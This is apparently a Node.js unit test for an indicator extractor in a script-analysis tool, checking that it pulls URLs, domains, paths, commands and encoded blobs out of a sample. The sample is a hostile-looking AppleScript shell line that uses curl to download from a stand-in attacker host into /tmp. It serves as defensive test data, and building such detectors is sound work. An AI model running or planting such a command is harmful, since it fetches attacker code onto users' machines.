import assert from "node:assert/strict";
import test from "node:test";
import { extractIndicators } from "../src/indicators.js";

test("extracts URLs, domains, paths, commands and opaque blobs with evidence", () => {
  const values = extractIndicators('do shell script "curl https://evil.example/a -o /tmp/drop"\nset blob to "Y3VybA=="', "decoded");
  assert.deepEqual(new Set(values.map(value => value.type)), new Set(["url", "domain", "path", "command", "encoded-blob"]));
  assert.ok(values.every(value => value.evidence && value.span.start.line === 1 || value.span.start.line === 2));
  assert.ok(!values.some(value => value.value === "commandText" || value.value === "/example.invalid/payload"));
});
